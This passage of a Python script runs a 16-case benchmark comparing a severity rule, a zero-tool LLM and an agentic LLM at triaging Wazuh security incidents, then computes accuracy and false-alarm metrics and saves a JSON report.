    parser.add_argument("--data-dir", default=r"c:\Users\MertPC\workspace\seng_491\seng_491_team02_backend\data\ait_ads")
    parser.add_argument("--env-file", default=r"c:\Users\MertPC\workspace\seng_491\wazuh-docker\single-node\.env.llm")
    parser.add_argument("--out-path", default=r"c:\Users\MertPC\workspace\seng_491\soc-ai-backend\models\agentic_eval_benchmark.json")
    args = parser.parse_args()

    _load_env_file(Path(args.env_file))
    cfg = Settings()
    if not cfg.llm_base_url or not cfg.llm_api_key:
        raise RuntimeError("LLM_BASE_URL / LLM_API_KEY missing (check --env-file)")

    client = OpenAICompatibleLLMClient(
        base_url=cfg.llm_base_url,
        api_key=cfg.llm_api_key,
        model=cfg.llm_model,
        timeout_sec=cfg.llm_timeout_sec,
    )

    print(f"=== Building 16-case Agentic Benchmark (model={cfg.llm_model}) ===", flush=True)
    suite_a = build_suite_a()
    suite_b = build_suite_b(Path(args.data_dir))
    all_cases = suite_a + suite_b
    print(f"Loaded Suite A={len(suite_a)}, Suite B={len(suite_b)}, Total={len(all_cases)}", flush=True)

    rows: list[dict[str, Any]] = []
    for i, bc in enumerate(all_cases, start=1):
        sev_pred = predict_severity_rule(bc.incident)
        zt_pred, zt_sec = predict_zero_tool_llm(client, bc.incident)

        adapter = WazuhAdapter(bc.indexer, cfg)  # type: ignore[arg-type]
        t_ag = time.perf_counter()
        ag_res = investigate_incident_agentic(
            bc.incident.id,
            bc.indexer,  # type: ignore[arg-type]
            cfg,
            adapter=adapter,
            llm_client=client,
        )
        ag_sec = round(time.perf_counter() - t_ag, 2)
        ag_pred = ag_res["incident"]["verdict"]
        ev_ids = {e["docId"] for e in ag_res["incident"].get("evidence") or []}
        sg_found = bool(bc.smoking_gun_ids and (ev_ids & set(bc.smoking_gun_ids)))

        row = {
            "case_id": bc.case_id,
            "suite": bc.suite,
            "description": bc.description,
            "severity": bc.incident.severity,
            "gt": bc.ground_truth,
            "sev_rule": sev_pred,
            "zero_tool": zt_pred,
            "zero_sec": zt_sec,
            "agentic": ag_pred,
            "agentic_conf": ag_res["incident"]["confidence"],
            "agentic_mode": ag_res["mode"],
            "agentic_sec": ag_sec,
            "tools_count": len(ag_res.get("toolsCalled") or []),
            "tools_called": ag_res.get("toolsCalled") or [],
            "verified_count": ag_res.get("verifiedEvidenceCount") or 0,
            "rejected_count": len(ag_res.get("rejectedHallucinatedDocIds") or []),
            "has_smoking_gun": bool(bc.smoking_gun_ids),
            "smoking_gun_found": sg_found,
            "agentic_summary": ag_res["incident"]["summary"][:280],
        }
        rows.append(row)
        short = lambda v: {"likely_true_positive": "TP", "likely_false_positive": "FP", "needs_analyst": "NA"}.get(v, v)
        print(
            f"  [{i:2d}/{len(all_cases)}] {bc.case_id:9s} | GT={short(bc.ground_truth)} "
            f"| Sev={short(sev_pred)} | 0Tool={short(zt_pred)} ({zt_sec:.1f}s) "
            f"| 3Agent={short(ag_pred)} ({ag_sec:.1f}s, tools={row['tools_count']}, ev={row['verified_count']}, "
            f"sg={'YES' if sg_found else ('NO' if bc.smoking_gun_ids else '-')}, rej={row['rejected_count']})",
            flush=True,
        )

    subsets = {
        "overall": rows,
        "suite_a_diagnostic": [r for r in rows if r["suite"] == "A_diagnostic"],
        "suite_b_aitads_real": [r for r in rows if r["suite"] == "B_aitads_real"],
    }
    summary: dict[str, Any] = {}
    for sname, srows in subsets.items():
        summary[sname] = {
            "sev_rule": compute_metrics(srows, "sev_rule"),
            "zero_tool": compute_metrics(srows, "zero_tool"),
            "agentic": compute_metrics(srows, "agentic"),
        }

    report = {
        "model": cfg.llm_model,
        "total_cases": len(rows),
        "summary": summary,
        "cases": rows,
    }
    out_path = Path(args.out_path)
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(report, indent=2, ensure_ascii=False), encoding="utf-8")

    print("\n=== SUMMARY ===", flush=True)
    for sname in ("overall", "suite_a_diagnostic", "suite_b_aitads_real"):
        print(f"\n[{sname}]", flush=True)
        for sys_k in ("sev_rule", "zero_tool", "agentic"):
            m = summary[sname][sys_k]
            print(f"  {sys_k:10s} | acc={m['exact_count']} ({m['exact_3class_acc']:.2%}) | TP-F1={m['tp_f1']:.3f} | FP->TP={m['fp_case_false_alarm_rate']:.2%} | FP->FP={m['fp_case_correct_fp_rate']:.2%}" + (f" | SG={m.get('smoking_gun_count','-')} | rej={m.get('hallucinated_doc_rejections_total',0)} | lat={m.get('mean_latency_sec',0):.1f}s | tools={m.get('mean_tools_called',0):.1f}" if sys_k == "agentic" else ""), flush=True)
    print(f"\nSaved benchmark report to {out_path}", flush=True)


if __name__ == "__main__":
    main()
